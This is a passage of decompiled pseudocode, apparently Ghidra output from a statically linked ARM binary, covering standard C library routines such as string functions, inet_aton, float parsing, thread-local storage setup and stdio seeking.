  uint *puVar4;
  uint uVar5;
  
  uVar5 = __c & 0xff;
  while( true ) {
    if (((uint)__s & 3) == 0) {
      uVar2 = uVar5 | uVar5 << 8;
      do {
        do {
          puVar4 = (uint *)__s;
          uVar3 = (uVar2 | uVar2 << 0x10) ^ *puVar4;
          __s = puVar4 + 1;
        } while (((~uVar3 ^ uVar3 + DAT_00022c9c) & DAT_00022ca0) == 0);
        puVar1 = puVar4;
      } while (((((byte)*puVar4 != uVar5) &&
                (puVar1 = (uint *)((int)puVar4 + 1), *(byte *)((int)puVar4 + 1) != uVar5)) &&
               (puVar1 = (uint *)((int)puVar4 + 2), *(byte *)((int)puVar4 + 2) != uVar5)) &&
              (puVar1 = (uint *)((int)puVar4 + 3), *(byte *)((int)puVar4 + 3) != uVar5));
      return puVar1;
    }
    if ((byte)*__s == uVar5) break;
    __s = (void *)((int)__s + 1);
  }
  return (uint *)__s;
}

// ---- strchrnul @ 00022ca4 ----

char * strchrnul(char *__s,int __c)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  
  uVar4 = __c & 0xff;
  for (; ((uint)__s & 3) != 0; __s = (char *)((int)__s + 1)) {
    if ((byte)*(uint *)__s == uVar4) {
      return (char *)(uint *)__s;
    }
    if ((byte)*(uint *)__s == 0) {
      return (char *)(uint *)__s;
    }
  }
  uVar2 = uVar4 | uVar4 << 8;
LAB_00022cdc:
  do {
    puVar5 = (uint *)__s;
    uVar3 = *puVar5;
    uVar1 = uVar3 ^ (uVar2 | uVar2 << 0x10);
    __s = (char *)(puVar5 + 1);
    if (((~uVar3 ^ uVar3 + DAT_00022d88) & DAT_00022d8c) == 0) {
      if (((~uVar1 ^ uVar1 + DAT_00022d88) & DAT_00022d8c) == 0) goto LAB_00022cdc;
    }
    if (((byte)*puVar5 == uVar4) || ((byte)*puVar5 == 0)) {
      return (char *)puVar5;
    }
    if (*(byte *)((int)puVar5 + 1) == uVar4) {
      return (char *)(byte *)((int)puVar5 + 1);
    }
    if (*(byte *)((int)puVar5 + 1) == 0) {
      return (char *)(byte *)((int)puVar5 + 1);
    }
    if (*(byte *)((int)puVar5 + 2) == uVar4) {
      return (char *)(byte *)((int)puVar5 + 2);
    }
    if (*(byte *)((int)puVar5 + 2) == 0) {
      return (char *)(byte *)((int)puVar5 + 2);
    }
    if (*(byte *)((int)puVar5 + 3) == uVar4) {
      return (char *)(byte *)((int)puVar5 + 3);
    }
    if (*(byte *)((int)puVar5 + 3) == 0) {
      return (char *)(byte *)((int)puVar5 + 3);
    }
  } while( true );
}

// ---- strcpy @ 00022d90 ----

char * strcpy(char *__dest,char *__src)

{
  char cVar1;
  char *pcVar2;
  
  pcVar2 = __dest;
  for (; cVar1 = *__src, *pcVar2 = cVar1, cVar1 != '\0'; __src = __src + 1) {
    pcVar2 = pcVar2 + 1;
  }
  return __dest;
}

// ---- strcspn @ 00022db4 ----

size_t strcspn(char *__s,char *__reject)

{
  byte bVar1;
  char *pcVar2;
  size_t sVar3;
  
  sVar3 = 0;
  while( true ) {
    bVar1 = *__s;
    __s = (char *)((byte *)__s + 1);
    if ((bVar1 == 0) || (pcVar2 = strchr(__reject,(uint)bVar1), pcVar2 != (char *)0x0)) break;
    sVar3 = sVar3 + 1;
  }
  return sVar3;
}

// ---- strspn @ 00022df8 ----

size_t strspn(char *__s,char *__accept)

{
  char cVar1;
  char *pcVar2;
  size_t sVar3;
  
  sVar3 = 0;
  do {
    pcVar2 = __accept;
    if (*__s == '\0') {
      return sVar3;
    }
    do {
      cVar1 = *pcVar2;
      if (cVar1 == '\0') {
        return sVar3;
      }
      pcVar2 = pcVar2 + 1;
    } while (*__s != cVar1);
    sVar3 = sVar3 + 1;
    __s = __s + 1;
  } while( true );
}

// ---- inet_aton @ 00022e44 ----

int inet_aton(char *__cp,in_addr *__inp)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  
  if (__cp == (char *)0x0) {
LAB_00022f28:
    iVar4 = 0;
  }
  else {
    uVar6 = 0;
    for (iVar4 = 1; iVar4 < 5; iVar4 = iVar4 + 1) {
      iVar2 = *(int *)(DAT_00022f34 + 0x22e58 + DAT_00022f38);
      if ((*(ushort *)((uint)(byte)*__cp * 2 + iVar2) & 8) == 0) goto LAB_00022f28;
      uVar5 = 0;
      while( true ) {
        uVar3 = (uint)(byte)*__cp;
        uVar1 = *(ushort *)(uVar3 * 2 + iVar2);
        if ((uVar1 & 8) == 0) break;
        uVar5 = uVar5 * 10 + -0x30 + uVar3;
        if (0xff < (int)uVar5) goto LAB_00022f28;
        __cp = (char *)((byte *)__cp + 1);
      }
      if (iVar4 == 4) {
        if ((uVar3 != 0) && ((uVar1 & 0x20) == 0)) goto LAB_00022f28;
      }
      else if (uVar3 != 0x2e) goto LAB_00022f28;
      __cp = (char *)((byte *)__cp + 1);
      uVar6 = uVar5 | uVar6 << 8;
    }
    if (__inp != (in_addr *)0x0) {
      __inp->s_addr =
           uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18;
    }
    iVar4 = 1;
  }
  return iVar4;
}

// ---- __strtofpmax @ 00022f3c ----

undefined8 __strtofpmax(byte *param_1,undefined4 *param_2,byte *param_3)

{
  ushort uVar1;
  byte *pbVar2;
  uint uVar3;
  int iVar4;
  ushort uVar5;
  int iVar6;
  undefined4 extraout_r3;
  undefined4 uVar7;
  int extraout_r3_00;
  int unaff_r4;
  int iVar8;
  undefined4 uVar9;
  byte *pbVar10;
  undefined4 uVar11;
  int iVar12;
  undefined4 uVar13;
  undefined8 uVar14;
  longlong lVar15;
  undefined8 uVar16;
  byte *local_30;
  
  iVar6 = DAT_000232d0 + 0x22f5c;
  pbVar10 = param_1;
  while( true ) {
    uVar3 = (uint)*pbVar10;
    iVar8 = *(int *)(iVar6 + DAT_000232d4);
    uVar1 = *(ushort *)(uVar3 * 2 + iVar8);
    uVar5 = uVar1 & 0x20;
    if ((uVar1 & 0x20) == 0) break;
    pbVar10 = pbVar10 + 1;
  }
  if (uVar3 == 0x2b) {
LAB_00022fb0:
    pbVar10 = pbVar10 + 1;
  }
  else if (uVar3 == 0x2d) {
    uVar5 = 1;
    goto LAB_00022fb0;
  }
  uVar14 = 0;
  iVar12 = -1;
  local_30 = (byte *)0x0;
  while( true ) {
    while( true ) {
      iVar4 = (int)((ulonglong)uVar14 >> 0x20);
      uVar7 = (undefined4)uVar14;
      uVar3 = (uint)*pbVar10;
      if ((*(ushort *)(uVar3 * 2 + iVar8) & 8) == 0) break;
      if (iVar12 < 0) {
        iVar12 = iVar12 + 1;
      }
      pbVar10 = pbVar10 + 1;
      if (((iVar12 != 0) || (uVar3 != 0x30)) && (iVar12 = iVar12 + 1, iVar12 < 0x12)) {
        uVar14 = __muldf3(uVar7,iVar4,0,DAT_000232d8);
        unaff_r4 = (int)uVar14;
        uVar16 = __aeabi_i2d(uVar3 - 0x30);
        uVar14 = __aeabi_dadd(unaff_r4,(int)((ulonglong)uVar14 >> 0x20),(int)uVar16,
                              (int)((ulonglong)uVar16 >> 0x20));
      }
    }
    if (uVar3 != 0x2e || local_30 != (byte *)0x0) break;
    pbVar10 = pbVar10 + 1;
    local_30 = pbVar10;
  }
  if (iVar12 < 0) {
    if (local_30 == (byte *)0x0) {
      iVar6 = iVar6 + DAT_000232dc;
      iVar8 = 0;
      do {
        iVar12 = 0;
        while( true ) {
          pbVar2 = pbVar10 + iVar12;
          iVar4 = iVar12 + iVar8 + 1;
          iVar12 = iVar12 + 1;
          if (*(byte *)(iVar4 + iVar6) != (*pbVar2 | 0x20)) break;
          if (*(char *)(iVar12 + iVar8 + 1 + iVar6) == '\0') {
            uVar14 = __aeabi_i2d(iVar8);
            uVar14 = __divdf3((int)uVar14,(int)((ulonglong)uVar14 >> 0x20),0,0);
            uVar7 = extraout_r3;
            if (uVar5 != 0) {
              uVar7 = (int)uVar14;
            }
            if (uVar5 != 0) {
              uVar14 = CONCAT44((int)((ulonglong)uVar14 >> 0x20) + -0x80000000,uVar7);
            }
            param_1 = pbVar10 + (*(byte *)(iVar6 + iVar8) - 2);
            goto LAB_000232b0;
          }
        }
        iVar8 = iVar8 + (uint)*(byte *)(iVar6 + iVar8);
      } while (*(char *)(iVar6 + iVar8) != '\0');
    }
    goto LAB_000232b0;
  }
  if (0x11 < iVar12) {
    param_3 = param_3 + iVar12 + -0x11;
  }
  if (local_30 != (byte *)0x0) {
    param_3 = local_30 + ((int)param_3 - (int)pbVar10);
  }
  if (uVar5 != 0) {
    unaff_r4 = iVar4 + -0x80000000;
  }
  if (uVar5 != 0) {
    iVar4 = unaff_r4;
  }
  uVar14 = CONCAT44(iVar4,uVar7);
  param_1 = pbVar10;
  if ((uVar3 | 0x20) == 0x65) {
    pbVar2 = pbVar10 + 1;
    if (pbVar10[1] == 0x2b) {
      iVar6 = 1;
LAB_00023190:
      pbVar2 = pbVar10 + 2;
    }
    else {
      if (pbVar10[1] == 0x2d) {
        iVar6 = -1;
        goto LAB_00023190;
      }
      iVar6 = 1;
    }
    iVar12 = 0;
    pbVar10 = pbVar2;
    while ((*(ushort *)((uint)*pbVar10 * 2 + iVar8) & 8) != 0) {
      if (iVar12 < 0x155) {
        iVar12 = iVar12 * 10 + -0x30 + (uint)*pbVar10;
      }
      pbVar10 = pbVar10 + 1;
    }
    param_3 = param_3 + iVar6 * iVar12;
    if (pbVar10 != pbVar2) {
      param_1 = pbVar10;
    }
  }
  iVar6 = __aeabi_dcmpeq(uVar7,iVar4,0,0);
  if (iVar6 == 0) {
    pbVar10 = param_3;
    if ((int)param_3 < 0) {
      pbVar10 = (byte *)-(int)param_3;
    }
    lVar15 = (ulonglong)DAT_000232d8 << 0x20;
    uVar14 = CONCAT44(iVar4,uVar7);
    while( true ) {
      uVar13 = (undefined4)((ulonglong)lVar15 >> 0x20);
      uVar11 = (undefined4)lVar15;
      uVar9 = (undefined4)((ulonglong)uVar14 >> 0x20);
      uVar7 = (undefined4)uVar14;
      if (pbVar10 == (byte *)0x0) break;
      if (((uint)pbVar10 & 1) != 0) {
        if ((int)param_3 < 0) {
          uVar14 = __divdf3();
        }
        else {
          uVar14 = __muldf3(uVar7,uVar9,uVar11,uVar13);
        }
      }
      lVar15 = __muldf3(uVar11,uVar13,uVar11,uVar13);
      pbVar10 = (byte *)((int)pbVar10 >> 1);
    }
    uVar16 = __muldf3(uVar7,uVar9,0,DAT_000232e0);
    iVar6 = __aeabi_dcmpeq(uVar7,uVar9,(int)uVar16,(int)((ulonglong)uVar16 >> 0x20));
    if (iVar6 != 0) {
      iVar6 = __aeabi_read_tp();
      *(undefined4 *)(iVar6 + *(int *)(extraout_r3_00 + 0x232ac)) = 0x22;
    }
  }
LAB_000232b0:
  if (param_2 != (undefined4 *)0x0) {
    *param_2 = param_1;
  }
  return uVar14;
}

// ---- init_static_tls @ 000232e8 ----

void init_static_tls(int param_1,undefined4 param_2)

{
  undefined4 uVar1;
  int *piVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  
  iVar3 = DAT_00023348 + 0x232f8;
  piVar2 = *(int **)(iVar3 + DAT_00023354);
  puVar5 = *(undefined4 **)(iVar3 + DAT_00023358);
  puVar4 = *(undefined4 **)(iVar3 + DAT_0002335c);
  uVar1 = **(undefined4 **)(iVar3 + DAT_00023350);
  **(uint **)(iVar3 + DAT_0002334c) = **(uint **)(iVar3 + DAT_0002334c) + 0xf + param_1 & 0xfffffff0
  ;
  *piVar2 = param_1;
  *puVar5 = param_2;
  *puVar4 = uVar1;
  return;
}

// ---- _dl_tls_setup @ 00023360 ----

undefined4 _dl_tls_setup(void)

{
  int iVar1;
  int iVar2;
  undefined4 *puVar3;
  int *piVar4;
  
  iVar1 = DAT_000233c4;
  iVar2 = DAT_000233b8 + 0x23370;
  piVar4 = *(int **)(iVar2 + DAT_000233bc);
  puVar3 = *(undefined4 **)(iVar2 + DAT_000233c0);
  *(undefined4 *)(iVar2 + DAT_000233c4) = 0x40;
  *puVar3 = 1;
  *piVar4 = iVar2 + iVar1;
  init_static_tls(0,0x10);
  return 0;
}

// ---- __tls_get_addr @ 000233c8 ----

int __tls_get_addr(undefined4 param_1,undefined4 param_2)

{
  int *piVar1;
  int extraout_r2;
  
  piVar1 = (int *)__aeabi_read_tp(param_1,param_2,param_1);
  return *(int *)(*piVar1 + 8) + *(int *)(extraout_r2 + 4);
}

// ---- __libc_setup_tls @ 000233ec ----

void __libc_setup_tls(int param_1,uint param_2)

{
  int iVar1;
  int iVar2;
  void *pvVar3;
  undefined4 *puVar4;
  int *piVar5;
  uint uVar6;
  int *piVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  bool bVar12;
  int local_34;
  int local_30;
  int local_2c;
  
  iVar11 = DAT_000235f4 + 0x23400;
  piVar7 = (int *)**(uint **)(iVar11 + DAT_000235f8);
  if (piVar7 != (int *)0x0) {
    for (piVar5 = piVar7; piVar5 < piVar7 + **(int **)(iVar11 + DAT_000235fc) * 8;
        piVar5 = piVar5 + 8) {
      if (*piVar5 == 7) {
        local_34 = piVar5[5];
        uVar8 = piVar5[7];
        local_30 = piVar5[4];
        local_2c = piVar5[2];
        if (param_2 < uVar8) {
          param_2 = uVar8;
        }
        if (uVar8 == 0) goto LAB_00023488;
        iVar1 = uVar8 - 1;
        uVar6 = uVar8;
        goto LAB_00023498;
      }
    }
  }
  uVar8 = 0;
  local_30 = 0;
  local_34 = 0;
  local_2c = 0;
LAB_00023488:
  iVar1 = 0;
  uVar6 = uVar8;
  if (uVar8 == 0) {
    uVar6 = 1;
  }
  else {
LAB_00023498:
    uVar9 = uVar6;
    uVar8 = uVar6;
    if (uVar6 != 0) goto LAB_000234a8;
  }
  uVar9 = 1;
LAB_000234a8:
  iVar2 = __aeabi_uidiv(iVar1 + param_1,uVar6);
  iVar2 = iVar2 * uVar9;
  pvVar3 = sbrk(**(int **)(iVar11 + DAT_00023600) + 0x490 + local_34 + param_2 + iVar2);
  iVar1 = DAT_00023604;
  piVar7 = (int *)((int)pvVar3 + param_2 + 0x48f & -param_2);
  *(undefined4 *)(iVar11 + DAT_00023604) = 0x3e;
  iVar1 = iVar11 + iVar1;
  iVar10 = iVar11 + DAT_00023608;
  *(int **)(iVar1 + 0x10) = (int *)((int)piVar7 + iVar2);
  *(int *)(iVar10 + 0x28) = iVar2;
  *(undefined1 *)(iVar1 + 0x14) = 1;
  memcpy((int *)((int)piVar7 + iVar2),local_2c,local_30);
  *piVar7 = iVar1 + 8;
  uVar6 = DAT_00023618;
  software_interrupt(0);
  if ((int *)0xfffff000 < piVar7) {
    abort();
  }
  piVar7 = *(int **)(iVar11 + DAT_00023610);
  puVar4 = *(undefined4 **)(iVar11 + DAT_00023614);
  *(undefined4 *)(iVar11 + DAT_00023618) = 0x40;
  *(int *)(iVar10 + 0x14) = local_2c;
  *(int *)(iVar10 + 0x18) = local_30;
  *puVar4 = 1;
  *(int *)(iVar10 + 0x1c) = local_34;
  bVar12 = uVar8 == 0;
  *(undefined4 *)(iVar10 + 0x2c) = 1;
  iVar11 = iVar11 + uVar6;
  if (bVar12) {
    uVar6 = 1;
    iVar1 = 0;
  }
  else {
    iVar1 = uVar8 - 1;
  }
  *(uint *)(iVar10 + 0x20) = uVar8;
  if (!bVar12) {
    uVar6 = uVar8;
  }
  *(int *)(iVar11 + 0x1c) = iVar10;
  *piVar7 = iVar11;
  if (bVar12) {
    uVar8 = uVar6;
  }
  iVar11 = __aeabi_uidiv(iVar1 + local_34);
  if (param_2 < 0x10) {
    param_2 = 0x10;
  }
  init_static_tls(uVar8 * iVar11 + iVar2,param_2);
  return;
}

// ---- __pthread_initialize_minimal @ 0002361c ----

void __pthread_initialize_minimal(void)

{
  __libc_setup_tls(8,0x10);
  return;
}

// ---- _dl_aux_init @ 00023628 ----

void _dl_aux_init(int param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  puVar1 = *(undefined4 **)(DAT_00023654 + 0x23638 + DAT_0002365c);
  uVar2 = *(undefined4 *)(param_1 + 0x1c);
  **(undefined4 **)(DAT_00023654 + 0x23638 + DAT_00023658) = *(undefined4 *)(param_1 + 0x2c);
  *puVar1 = uVar2;
  return;
}

// ---- _dl_nothread_init_static_tls @ 00023660 ----

void _dl_nothread_init_static_tls(int param_1,undefined4 param_2)

{
  int *piVar1;
  void *__s;
  int iVar2;
  int extraout_r2;
  int extraout_r3;
  
  piVar1 = (int *)__aeabi_read_tp(param_1,param_2,*(undefined4 *)(param_1 + 0x28),
                                  *(undefined4 *)(param_1 + 0x2c));
  iVar2 = *piVar1;
  *(void **)(extraout_r3 * 8 + iVar2) = (void *)((int)piVar1 + extraout_r2);
  *(undefined1 *)(extraout_r3 * 8 + iVar2 + 4) = 1;
  __s = mempcpy((void *)((int)piVar1 + extraout_r2),*(void **)(param_1 + 0x14),
                *(size_t *)(param_1 + 0x18));
  memset(__s,0,*(int *)(param_1 + 0x1c) - *(int *)(param_1 + 0x18));
  return;
}

// ---- brk @ 000236b8 ----
int brk(void *__addr)

{
  software_interrupt(0);
  *(void **)(DAT_00023704 + 0x236c8 + DAT_00023708) = __addr;
  return 0;
}

// ---- __sigsetjmp @ 00023710 ----

void __sigsetjmp(undefined4 *param_1)

{
  undefined4 unaff_r4;
  undefined4 unaff_r5;
  undefined4 unaff_r6;
  undefined4 unaff_r7;
  undefined4 unaff_r8;
  undefined4 unaff_r9;
  undefined4 unaff_r10;
  undefined4 unaff_r11;
  undefined4 unaff_lr;
  
  *param_1 = unaff_r4;
  param_1[1] = unaff_r5;
  param_1[2] = unaff_r6;
  param_1[3] = unaff_r7;
  param_1[4] = unaff_r8;
  param_1[5] = unaff_r9;
  param_1[6] = unaff_r10;
  param_1[7] = unaff_r11;
  param_1[8] = register0x00000054;
  param_1[9] = unaff_lr;
  __sigjmp_save();
  return;
}

// ---- __getdents64 @ 0002371c ----

uint __getdents64(uint param_1,undefined4 *param_2,int param_3)

{
  ushort uVar1;
  uint __fd;
  int iVar2;
  undefined4 extraout_r2;
  int extraout_r2_00;
  int extraout_r3;
  undefined4 uVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  uint uVar9;
  __off64_t _Var10;
  int aiStack_48 [3];
  undefined4 *local_3c;
  undefined4 *local_38;
  uint local_34;
  
  iVar2 = -(param_3 + 0xeU & 0xfffffff8);
  puVar6 = (undefined4 *)((int)aiStack_48 + iVar2 + 8);
  local_34 = param_1;
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    if (param_1 != 0xffffffff) {
      uVar7 = 0xffffffff;
      uVar8 = 0xffffffff;
      local_38 = (undefined4 *)((int)puVar6 + param_1);
      local_3c = (undefined4 *)((int)param_2 + param_3);
      puVar4 = param_2;
      while( true ) {
        __fd = local_34;
        if (local_38 <= puVar6) break;
        uVar1 = *(ushort *)(puVar6 + 4);
        uVar9 = uVar1 + 7 & 0xfffffff8;
        puVar5 = (undefined4 *)((int)puVar4 + uVar9);
        if (local_3c < puVar5) {
          *(undefined4 *)((int)aiStack_48 + iVar2) = 0;
          _Var10 = lseek64(__fd,CONCAT44(uVar8,uVar7),*(int *)((int)aiStack_48 + iVar2));
          if (puVar4 == param_2) {
            iVar2 = __aeabi_read_tp((int)_Var10,(int)((ulonglong)_Var10 >> 0x20),DAT_00023860);
            *(undefined4 *)(iVar2 + *(int *)(extraout_r2_00 + 0x237f4)) = 0x16;
            return 0xffffffff;
          }
          break;
        }
        uVar3 = puVar6[1];
        uVar7 = puVar6[2];
        uVar8 = puVar6[3];
        *puVar4 = *puVar6;
        puVar4[1] = uVar3;
        puVar4[2] = uVar7;
        puVar4[3] = uVar8;
        *(short *)(puVar4 + 4) = (short)uVar9;
        *(undefined1 *)((int)puVar4 + 0x12) = *(undefined1 *)((int)puVar6 + 0x12);
        memcpy((int)puVar4 + 0x13,(int)puVar6 + 0x13,uVar1 - 0x13);
        puVar6 = (undefined4 *)((int)puVar6 + (uint)*(ushort *)(puVar6 + 4));
        puVar4 = puVar5;
      }
      param_1 = (int)puVar4 - (int)param_2;
    }
  }
  else {
    iVar2 = __aeabi_read_tp(param_1,param_1,-param_1,*(undefined4 *)(DAT_0002385c + 0x23770));
    param_1 = 0xffffffff;
    *(undefined4 *)(iVar2 + extraout_r3) = extraout_r2;
  }
  return param_1;
}

// ---- mbrtowc @ 00023864 ----

size_t mbrtowc(wchar_t *__pwc,char *__s,size_t __n,mbstate_t *__p)

{
  size_t sVar1;
  char *local_1c;
  wchar_t local_18;
  char local_11 [5];
  
  if (__p == (mbstate_t *)0x0) {
    __p = (mbstate_t *)(DAT_00023908 + 0x23878 + DAT_0002390c);
  }
  if (__s == (char *)0x0) {
    local_11[0] = '\0';
    __s = local_11;
    __pwc = (wchar_t *)0x0;
LAB_000238c0:
    local_1c = __s;
    sVar1 = mbsnrtowcs(&local_18,&local_1c,0xffffffff,1,__p);
    if ((int)sVar1 < 0) {
      return sVar1;
    }
    if (__pwc == (wchar_t *)0x0) {
      return sVar1;
    }
LAB_000238f0:
    *__pwc = local_18;
  }
  else {
    if (*__s == '\0') {
      if (__pwc != (wchar_t *)0x0) {
        sVar1 = 0;
        local_18 = L'\0';
        goto LAB_000238f0;
      }
    }
    else if (__n != 0) goto LAB_000238c0;
    sVar1 = 0;
  }
  return sVar1;
}

// ---- mbsnrtowcs @ 00023910 ----

size_t mbsnrtowcs(wchar_t *__dst,char **__src,size_t __nmc,size_t __len,mbstate_t *__ps)

{
  int extraout_r2;
  size_t sVar1;
  int iVar2;
  wchar_t wVar3;
  byte *pbVar4;
  bool bVar5;
  wchar_t local_c;
  
  if (__ps == (mbstate_t *)0x0) {
    __ps = (mbstate_t *)(DAT_000239ec + 0x2392c + DAT_000239f0);
  }
  if ((mbstate_t *)__dst == __ps || __dst == (wchar_t *)0x0) {
    bVar5 = __dst == (wchar_t *)0x0;
    __dst = &local_c;
    if (bVar5) {
      __len = 0xffffffff;
      iVar2 = 0;
    }
    else {
      iVar2 = 0;
    }
  }
  else {
    iVar2 = 1;
  }
  if (__len < __nmc) {
    __nmc = __len;
  }
  pbVar4 = (byte *)*__src;
  sVar1 = __nmc;
  do {
    if (sVar1 == 0) {
LAB_000239cc:
      if (__dst != &local_c) {
        *__src = (char *)pbVar4;
      }
      return __nmc - sVar1;
    }
    wVar3 = (wchar_t)*pbVar4;
    pbVar4 = pbVar4 + 1;
    *__dst = wVar3;
    if (wVar3 == L'\0') {
      pbVar4 = (byte *)0x0;
      goto LAB_000239cc;
    }
    if (0x7f < (uint)wVar3) {
      iVar2 = __aeabi_read_tp(__dst,__nmc,DAT_000239f4);
      *(undefined4 *)(iVar2 + *(int *)(extraout_r2 + 0x239b0)) = 0x54;
      return 0xffffffff;
    }
    __dst = __dst + iVar2;
    sVar1 = sVar1 - 1;
  } while( true );
}

// ---- fseek @ 000239f8 ----

int fseek(FILE *__stream,__off_t __off,int __whence)

{
  int iVar1;
  
  iVar1 = fseeko64(__stream,(longlong)__off,__whence);
  return iVar1;
}

// ---- ungetc @ 00023a1c ----

int ungetc(int __c,FILE *__stream)

{
  ushort uVar1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  char *pcVar3;
  undefined4 extraout_r1_00;
  int *extraout_r2;
  int *piVar4;
  int *extraout_r2_00;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int *piVar8;
  int iVar9;
  _IO_FILE *p_Var10;
  bool bVar11;
  undefined8 uVar12;
  
  p_Var10 = __stream->_chain;
  if (p_Var10 == (_IO_FILE *)0x0) {
    uVar12 = __aeabi_read_tp();
    iVar5 = (int)((ulonglong)uVar12 >> 0x20);
    iVar9 = (int)uVar12 + -0x490;
    if (*(int *)(iVar5 + 0x40) != iVar9) {
      piVar8 = (int *)(iVar5 + 0x38);
      uVar2 = 1;
      piVar4 = piVar8;
      do {
        iVar5 = *piVar4;
        bVar11 = true;
        if (iVar5 != 0) goto LAB_00023a80;
        (*(code *)&SUB_ffff0fc0)(0,uVar2);
        uVar2 = extraout_r1;
        piVar4 = extraout_r2;
      } while (!bVar11);
      iVar5 = 0;
LAB_00023a80:
      if (iVar5 != 0) {
        __lll_lock_wait_private(piVar8);
      }
      __stream->_old_offset = iVar9;
    }
    __stream->_flags2 = __stream->_flags2 + 1;
  }
  pcVar3 = __stream->_IO_write_base;
  bVar11 = 0xfffffffe < (uint)__c;
  if (__c != -1) {
    bVar11 = __stream->_IO_write_end <= pcVar3;
  }
  if (((bVar11) || (pcVar3 <= __stream->_IO_read_end)) || ((uint)(byte)pcVar3[-1] != (__c & 0xffU)))
  {
    if ((0x80 < ((ushort)__stream->_flags & 0x83)) ||
       (iVar5 = __stdio_trans2r_o(__stream,0x80), iVar5 == 0)) {
      uVar1 = (ushort)__stream->_flags;
      if ((((uVar1 & 2) == 0) || (((uVar1 & 1) == 0 && (__stream->_IO_backup_base == (char *)0x0))))
         && (__c != -1)) {
        *(short *)&__stream->_flags = (short)((uVar1 + 1) * 0x10000 >> 0x10);
        iVar5 = __stream->_flags;
        __stream->_IO_backup_base = (char *)0x1;
        __stream->_IO_write_end = __stream->_IO_read_end;
        *(int *)(__stream->_shortbuf + (uVar1 + 1 & 1) * 4 + -0x23) = __c;
        *(ushort *)&__stream->_flags = (ushort)iVar5 & 0xfffb;
        goto LAB_00023b70;
      }
    }
    __c = -1;
  }
  else {
    __stream->_IO_write_base = pcVar3 + -1;
    *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xfffb;
  }
LAB_00023b70:
  if ((p_Var10 == (_IO_FILE *)0x0) &&
     (iVar5 = __stream->_flags2 + -1, __stream->_flags2 = iVar5, iVar5 == 0)) {
    __stream->_old_offset = 0;
    do {
      uVar7 = __stream->_fileno;
      uVar2 = 0;
      piVar4 = &__stream->_fileno;
      do {
        uVar6 = *piVar4;
        bVar11 = uVar7 <= uVar6;
        if (uVar6 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar2);
        uVar2 = extraout_r1_00;
        piVar4 = extraout_r2_00;
        uVar6 = uVar7;
      } while (!bVar11);
    } while (uVar6 != uVar7);
    if (1 < (int)uVar6) {
      software_interrupt(0);
    }
  }
  return __c;
}

// ---- fseeko64 @ 00023bfc ----

int fseeko64(FILE *__stream,__off64_t __off,int __whence)

{
  int iVar1;
  undefined4 in_r1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int extraout_r2;
  int *extraout_r2_00;
  char *pcVar3;
  int *piVar4;
  int *extraout_r2_01;
  uint uVar5;
  uint uVar6;
  int iVar7;
  _IO_FILE *p_Var8;
  bool bVar9;
  __off64_t local_28;
  
  if ((uint)__whence < 3) {
    p_Var8 = __stream->_chain;
    local_28 = __off;
    if (p_Var8 == (_IO_FILE *)0x0) {
      iVar7 = __aeabi_read_tp();
      if (__stream->_old_offset != iVar7 + -0x490) {
        uVar2 = 1;
        piVar4 = &__stream->_fileno;
        do {
          iVar1 = *piVar4;
          bVar9 = true;
          if (iVar1 != 0) goto LAB_00023c88;
          (*(code *)&SUB_ffff0fc0)(0,uVar2);
          uVar2 = extraout_r1;
          piVar4 = extraout_r2_00;
        } while (!bVar9);
        iVar1 = 0;
LAB_00023c88:
        if (iVar1 != 0) {
          __lll_lock_wait_private(&__stream->_fileno);
        }
        __stream->_old_offset = iVar7 + -0x490;
      }
      __stream->_flags2 = __stream->_flags2 + 1;
    }
    if (((((__stream->_flags & 0x40) == 0) || (iVar7 = __stdio_wcommit(__stream), iVar7 == 0)) &&
        ((__whence != 1 || (iVar7 = __stdio_adjust_position(__stream,&local_28), -1 < iVar7)))) &&
       (iVar7 = __stdio_seek(__stream,&local_28,__whence), -1 < iVar7)) {
      pcVar3 = __stream->_IO_read_end;
      iVar7 = 0;
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xffb8;
      __stream->_IO_buf_base = pcVar3;
      __stream->_IO_write_base = pcVar3;
      __stream->_IO_write_ptr = pcVar3;
      __stream->_IO_write_end = pcVar3;
      __stream->_IO_save_end = (char *)0x0;
      *(undefined1 *)((int)&__stream->_flags + 2) = 0;
    }
    else {
      iVar7 = -1;
    }
    if ((p_Var8 == (_IO_FILE *)0x0) &&
       (iVar1 = __stream->_flags2 + -1, __stream->_flags2 = iVar1, iVar1 == 0)) {
      __stream->_old_offset = 0;
      do {
        uVar6 = __stream->_fileno;
        uVar2 = 0;
        piVar4 = &__stream->_fileno;
        do {
          uVar5 = *piVar4;
          bVar9 = uVar6 <= uVar5;
          if (uVar5 != uVar6) break;
          (*(code *)&SUB_ffff0fc0)(uVar6,uVar2);
          uVar2 = extraout_r1_00;
          piVar4 = extraout_r2_01;
          uVar5 = uVar6;
        } while (!bVar9);
      } while (uVar5 != uVar6);
      if (1 < (int)uVar5) {
        software_interrupt(0);
      }
    }
  }
  else {
    iVar1 = __aeabi_read_tp(__stream,in_r1,DAT_00023db8);
    iVar7 = -1;
    *(undefined4 *)(iVar1 + *(int *)(extraout_r2 + 0x23c24)) = 0x16;
  }
  return iVar7;
}

// ---- __stdio_READ @ 00023dbc ----

uint __stdio_READ(ushort *param_1,void *param_2,size_t param_3)

{
  ushort uVar1;
  uint uVar2;
  
  uVar1 = *param_1;
  if ((uVar1 & 4) == 0) {
    if ((int)param_3 < 0) {
      param_3 = 0x7fffffff;
    }
    uVar2 = read(*(int *)(param_1 + 2),param_2,param_3);
    if ((int)uVar2 < 1) {
      if (uVar2 == 0) {
        *param_1 = *param_1 | 4;
      }
      else {
        *param_1 = *param_1 | 8;
        uVar2 = uVar1 & 4;
